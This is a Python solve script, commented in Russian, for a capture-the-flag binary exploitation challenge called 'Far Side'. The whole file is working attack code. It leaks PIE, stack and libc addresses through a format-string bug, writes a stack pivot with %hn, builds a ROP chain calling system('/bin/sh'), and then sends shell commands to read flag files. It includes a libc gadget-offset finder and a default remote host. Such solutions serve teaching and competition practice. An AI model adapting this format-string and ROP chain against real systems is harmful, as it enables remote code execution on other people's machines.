#!/usr/bin/env python3
"""Far Side (CyberOlymp, pwn 500) — format-string -> stack pivot -> ROP.

Без внешних зависимостей (pwntools не нужен): свой мини-«tube» для
локального процесса, docker-контейнера или TCP-сокета.

Примеры:
    python3 solve.py                  # локально в docker (точный образ ubuntu 24.04)
    python3 solve.py --target local   # локальный бинарник на libc хоста
    python3 solve.py --target remote --host 136.234.71.172 --port 1337
    python3 solve.py --target docker --libc /path/to/libc.so.6
"""

from __future__ import annotations

import argparse
import os
import re
import select
import socket
import subprocess
import sys
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent
FILES = BASE / "files"
BINARY = FILES / "farside"

# Образ из Dockerfile задания; в нём ровно GLIBC 2.39-0ubuntu8.7.
IMAGE = "ubuntu@sha256:84e77dee7d1bc93fb029a45e3c6cb9d8aa4831ccfcc7103d36e876938d28895b"

# Оффсеты Ubuntu GLIBC 2.39-0ubuntu8.7 (совпадают с райтапом).
SYSTEM = 0x58750
BINSH = 0x1CB42F
POP_RDI = 0x10F78B
RET = 0x2882F
MAINRET_LIBC = 0x2A1CA  # __libc_start_call_main + 0x2a1ca

GAMEBASES_OFF = 0x5070  # &game.bases[0] от базы PIE
DRIVE_FROM_MAIN = 0x464  # pending.drive_data от main_rbp
K = 0x8C  # смещение ROP внутри drive_data (выравнивание под system)

PREFIX = len(b"Shielded drive retransmission packet\n") + len(
    b"Retransmitted telemetry: "
)


# --------------------------------------------------------------------------- #
# Мини-tube: одинаковый интерфейс для процесса/контейнера и сокета.
# --------------------------------------------------------------------------- #
class ProcTube:
    def __init__(self, argv: list[str]):
        self.proc = subprocess.Popen(
            argv,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            bufsize=0,
        )
        self.buf = b""

    def _read(self, timeout: float) -> bytes:
        r, _, _ = select.select([self.proc.stdout], [], [], timeout)
        if not r:
            return b""
        chunk = os.read(self.proc.stdout.fileno(), 65536)
        if not chunk:
            raise EOFError("процесс закрыл stdout")
        return chunk

    def recvuntil(self, marker: bytes, timeout: float = 15.0) -> bytes:
        deadline = time.time() + timeout
        while marker not in self.buf:
            remain = deadline - time.time()
            if remain <= 0:
                tail = self.buf[-400:].decode("latin1", "replace")
                raise TimeoutError(f"не дождался {marker!r}; хвост буфера: {tail!r}")
            self.buf += self._read(min(0.2, remain))
        i = self.buf.index(marker) + len(marker)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def recvall(self, timeout: float = 5.0) -> bytes:
        deadline = time.time() + timeout
        out = b""
        while time.time() < deadline:
            try:
                chunk = self._read(0.3)
            except EOFError:
                break
            if chunk:
                out += chunk
                deadline = time.time() + 1.0
        out += self.buf
        self.buf = b""
        return out

    def send(self, data: bytes) -> None:
        os.write(self.proc.stdin.fileno(), data)

    sendline = lambda self, data: self.send(data + b"\n")  # noqa: E731

    def close(self) -> None:
        try:
            self.proc.kill()
        except OSError:
            pass


class SockTube:
    def __init__(self, host: str, port: int):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.buf = b""

    def _read(self, timeout: float) -> bytes:
        r, _, _ = select.select([self.sock], [], [], timeout)
        if not r:
            return b""
        chunk = self.sock.recv(65536)
        if not chunk:
            raise EOFError("сокет закрыт")
        return chunk

    recvuntil = ProcTube.recvuntil
    recvall = ProcTube.recvall

    def send(self, data: bytes) -> None:
        self.sock.sendall(data)

    sendline = lambda self, data: self.send(data + b"\n")  # noqa: E731

    def close(self) -> None:
        self.sock.close()


# --------------------------------------------------------------------------- #
# Взаимодействие с игрой.
# --------------------------------------------------------------------------- #
def launch_rocket(tube, name: bytes, payload: bytes) -> None:
    """Вызывать, когда уже прочитан prompt 'Choice: '."""
    tube.send(b"1\n")
    tube.recvuntil(b"First module: ")
    tube.send(b"1\n")  # advanced communications
    tube.recvuntil(b"Second module: ")
    tube.send(b"4\n")  # shielded drive
    tube.recvuntil(b"Destination: ")
    tube.send(b"1\n")  # new moonbase
    tube.recvuntil(b"characters): ")
    tube.send(name + b"\n")
    tube.recvuntil(b"Drive telemetry length: ")
    tube.send(str(len(payload)).encode() + b"\n")
    tube.recvuntil(b"raw bytes now: ")
    tube.send(payload)


def show_report(tube, index: int) -> bytes:
    """Вызывать, когда уже прочитан prompt 'Choice: '."""
    tube.send(b"2\n")
    tube.recvuntil(b"(0 to return): ")
    tube.send(str(index).encode() + b"\n")
    return tube.recvuntil(b"=== END REPORT ===", timeout=30)


def libc_offsets(path: str) -> dict[str, int]:
    """Посчитать оффсеты по конкретной libc (для не-8.7)."""
    data = Path(path).read_bytes()
    out = subprocess.check_output(["readelf", "-sW", path], text=True)
    system = None
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 8 and parts[7].startswith("system@@"):
            system = int(parts[1], 16)
            break
    if system is None:
        raise RuntimeError("не нашёл symbol system в libc")

    # .text: vaddr, file offset, size — чтобы не поймать 5f c3 в данных.
    sections = subprocess.check_output(["readelf", "-SW", path], text=True)
    m = re.search(
        r"\[\s*\d+\]\s+\.text\s+\S+\s+([0-9a-f]+)\s+([0-9a-f]+)\s+([0-9a-f]+)",
        sections,
    )
    if not m:
        raise RuntimeError("не нашёл секцию .text в libc")
    vaddr, off, size = (int(x, 16) for x in m.groups())
    text = data[off : off + size]
    i = text.find(b"\x5f\xc3")  # pop rdi ; ret
    if i < 0:
        raise RuntimeError("не нашёл gadget pop rdi; ret")
    binsh = data.find(b"/bin/sh\x00")
    if binsh < 0:
        raise RuntimeError("не нашёл /bin/sh")
    return {
        "system": system,
        "binsh": binsh,
        "pop_rdi": vaddr + i,
        "ret": vaddr + i + 1,  # байт c3 сразу за pop rdi
    }


# --------------------------------------------------------------------------- #
def exploit(tube, off: dict[str, int]) -> str | None:
    # 1. Зонд.
    tube.recvuntil(b"Choice: ", timeout=30)
    tube.send(b"1\n")
    tube.recvuntil(b"Probe launched")
    tube.recvuntil(b"Choice: ")

    # 2. Утечки: PIE, main_rbp, адрес возврата в libc.
    leak_payload = b"LEAK:%9$p,%14$p,%19$p,END"
    launch_rocket(tube, b"A", leak_payload)
    report = show_report(tube, 1)
    m = re.search(
        rb"LEAK:(0x[0-9a-f]+),(0x[0-9a-f]+),(0x[0-9a-f]+),END", report
    )
    if not m:
        raise RuntimeError(f"не нашёл утечки в отчёте: {report[-500:]!r}")
    arg9, arg14, arg19 = (int(x, 16) for x in m.groups())
    pie = arg9 - GAMEBASES_OFF
    main_rbp = arg14
    libc = arg19 - MAINRET_LIBC
    print(f"[+] &game.bases[0] = {arg9:#x}  -> PIE       = {pie:#x}")
    print(f"[+] main_rbp       = {main_rbp:#x}")
    print(f"[+] libc ret       = {arg19:#x}  -> libc base = {libc:#x}")
    if libc & 0xFFF:
        raise RuntimeError("libc base не выровнен по странице — неверный оффсет")
    if pie & 0xFFF:
        raise RuntimeError("PIE base не выровнен по странице — неверный оффсет")

    # 3. Пишем младшие 2 байта pivot в сохранённый rbp show_bases (arg10).
    chain = main_rbp - DRIVE_FROM_MAIN + K
    pivot = chain - 8
    target16 = pivot & 0xFFFF
    width = (target16 - PREFIX) & 0xFFFF or 0x10000
    fmt = b"%1$" + str(width).encode() + b"c%10$hn"
    payload = (fmt + b"\x00").ljust(K, b"\x90")
    payload += b"".join(
        (
            (libc + off["pop_rdi"]).to_bytes(8, "little"),
            (libc + off["binsh"]).to_bytes(8, "little"),
            (libc + off["ret"]).to_bytes(8, "little"),
            (libc + off["system"]).to_bytes(8, "little"),
        )
    )
    print(
        f"[+] chain={chain:#x} pivot={pivot:#x} target16={target16:#x} "
        f"width={width} payload_len={len(payload)}"
    )

    tube.recvuntil(b"Choice: ")
    launch_rocket(tube, b"B", payload)
    show_report(tube, 2)

    # 4. Выход из меню: leave; ret -> pivot -> system("/bin/sh").
    tube.recvuntil(b"Choice: ")
    tube.send(b"3\n")
    time.sleep(1)
    tube.send(
        b"cat /flag 2>/dev/null; cat /srv/flag 2>/dev/null; "
        b"cat /app/flag.txt 2>/dev/null; cat flag.txt 2>/dev/null; "
        b"echo __PWNED__\n"
    )
    out = tube.recvall(timeout=5)

    text = out.decode("latin1", "replace")
    print("----- вывод шелла -----")
    print(text[-4000:])
    print("-----------------------")
    m = re.search(r"[A-Za-z0-9_]+\{[^}\r\n]+\}", text)
    return m.group(0) if m else None


def main() -> None:
    global MAINRET_LIBC
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", choices=["docker", "local", "remote"], default="docker")
    ap.add_argument("--host", default="136.234.71.172")
    ap.add_argument("--port", type=int, default=1337)
    ap.add_argument("--binary", default=str(BINARY))
    ap.add_argument("--image", default=IMAGE)
    ap.add_argument("--libc", help="libc, по которой пересчитать оффсеты")
    ap.add_argument("--mainret", type=int, default=MAINRET_LIBC)
    args = ap.parse_args()

    off = {
        "system": SYSTEM,
        "binsh": BINSH,
        "pop_rdi": POP_RDI,
        "ret": RET,
    }
    mainret = args.mainret
    if args.libc:
        off = libc_offsets(args.libc)
        print(
            "[+] оффсеты из libc: "
            + " ".join(f"{k}={v:#x}" for k, v in off.items())
            + f" mainret={mainret:#x}"
        )

    MAINRET_LIBC = mainret

    if args.target == "remote":
        tube = SockTube(args.host, args.port)
        label = f"remote {args.host}:{args.port}"
    elif args.target == "local":
        tube = ProcTube([args.binary])
        label = args.binary
    else:
        if not FILES.exists():
            sys.exit(f"[!] нет папки {FILES}")
        tube = ProcTube(
            [
                "docker",
                "run",
                "--rm",
                "-i",
                "-v",
                f"{FILES}:/app:ro",
                args.image,
                "/app/farside",
            ]
        )
        label = f"docker {args.image}"

    print(f"[+] target: {label}")
    try:
        flag = exploit(tube, off)
    finally:
        tube.close()

    if flag:
        print(f"[+] ФЛАГ: {flag}")
    else:
        print("[!] флаг не найден", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
